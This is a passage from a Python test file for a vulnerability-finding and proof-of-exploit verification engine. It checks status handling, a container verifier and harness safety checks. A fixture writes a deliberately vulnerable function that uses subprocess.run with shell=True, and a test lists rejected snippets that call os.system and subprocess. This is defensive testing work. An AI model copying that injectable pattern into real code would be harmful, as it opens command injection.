    ready_path = out_root / "READY_TO_CLICK_SUBMIT.md"
    ready_path.write_text("# Ready\n- existing\n", encoding="utf-8")

    wres = write_local_high_signal_leads(out_root, leads, cycle_label="cycle_0001")
    md_path = Path(wres["markdown_path"])
    json_path = Path(wres["json_path"])
    assert md_path == out_root / "local_leads" / "HIGH_SIGNAL_LEADS.md"
    assert json_path == out_root / "local_leads" / "high_signal_leads.json"
    assert LOCAL_TRIAGE_HEADER in md_path.read_text(encoding="utf-8")
    assert json.loads(json_path.read_text(encoding="utf-8"))["lead_count"] == 3
    assert ready_path.read_text(encoding="utf-8") == "# Ready\n- existing\n"
    assert not (out_root / "hackerone_drafts").exists()


def test_pass3_review_hardening_fixes(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    import ast
    from engine.fast_poe_escalator import _apply_refutation, _apply_static_invariant_promotion
    from engine.poe_container_verifier import (
        ContainerPOEVerifier,
        generate_verification_test,
        validate_generated_harness_safety,
    )

    # 1. _apply_refutation & _apply_static_invariant_promotion with sandboxed_unit_reproducer do not raise NameError
    ref_cand: dict[str, Any] = {"title": "Guarded helper"}
    _apply_refutation(ref_cand, reason="guard_blocked", oracle_id="sandboxed_unit_reproducer")
    assert ref_cand["epistemic_status"] == "REFUTED"
    assert "sandboxed_unit_reproducer" in ref_cand["independent_oracles"]

    stat_cand: dict[str, Any] = {"title": "Static witness"}
    _apply_static_invariant_promotion(stat_cand, oracle_id="sandboxed_unit_reproducer", witness={"k": 1})
    assert stat_cand["epistemic_status"] == "PROVEN_STATIC_INVARIANT"

    # 2. Benign string-echo function does NOT promote in verify_command_injection, while subprocess.run(shell=True) DOES
    monkeypatch.setattr(ContainerPOEVerifier, "resolve_docker_bin", lambda self: None)
    monkeypatch.setattr(ContainerPOEVerifier, "check_docker_available", lambda self: (False, "disabled"))

    cmd_repo = tmp_path / "cmd_repo"
    (cmd_repo / "src").mkdir(parents=True)
    (cmd_repo / "src" / "echo_safe.py").write_text(
        "def echo_str(s: str) -> str:\n    return s\n",
        encoding="utf-8",
    )
    (cmd_repo / "src" / "cmd_vuln.py").write_text(
        "import subprocess\ndef run_shell(cmd: str):\n    return subprocess.run(cmd, shell=True)\n",
        encoding="utf-8",
    )

    verifier = ContainerPOEVerifier(allow_local_sandbox_fallback=True, enable_llm_harness=False)
    res_echo = verifier.verify_finding(
        {
            "finding_id": "ECHO-FP-1",
            "cwe": "CWE-78",
            "severity": "HIGH",
            "title": "Command injection false positive on echo_str",
            "file_path": "src/echo_safe.py",
            "line": 1,
            "function_name": "echo_str",
        },
        repo_path=cmd_repo,
    )
    assert res_echo.verified is False
    assert res_echo.poe_level < 3

    res_cmd = verifier.verify_finding(
        {
            "finding_id": "CMD-TP-1",
            "cwe": "CWE-78",
            "severity": "HIGH",
            "title": "Command injection via subprocess.run shell=True",
            "file_path": "src/cmd_vuln.py",
            "line": 3,
            "function_name": "run_shell",
        },
        repo_path=cmd_repo,
    )
    assert res_cmd.verified is True
    assert res_cmd.poe_level == 3

    # 3. validate_generated_harness_safety rejects from os import system & import subprocess as sp
    for bad_py in (
        "from os import system\nsystem('id')\n",
        "import subprocess as sp\nsp.run(['id'])\n",
    ):
        ok_bad, viols = validate_generated_harness_safety(bad_py, language="python")
        assert ok_bad is False and len(viols) >= 1

    # 4. Generated verification script compiles cleanly as Python and has no broken `+ fn_name +` Go syntax
    _mode, go_script, _meta = generate_verification_test(
        {
            "finding_id": "GO-PATH-1",
            "cwe": "CWE-22",
            "severity": "HIGH",
            "title": "Path traversal in ResolvePath",
            "file_path": "pkg/files.go",
            "line": 10,
            "function_name": "ResolvePath",
        },
        repo_path=cmd_repo,
    )
    ast.parse(go_script)
    assert "+ fn_name +" not in go_script

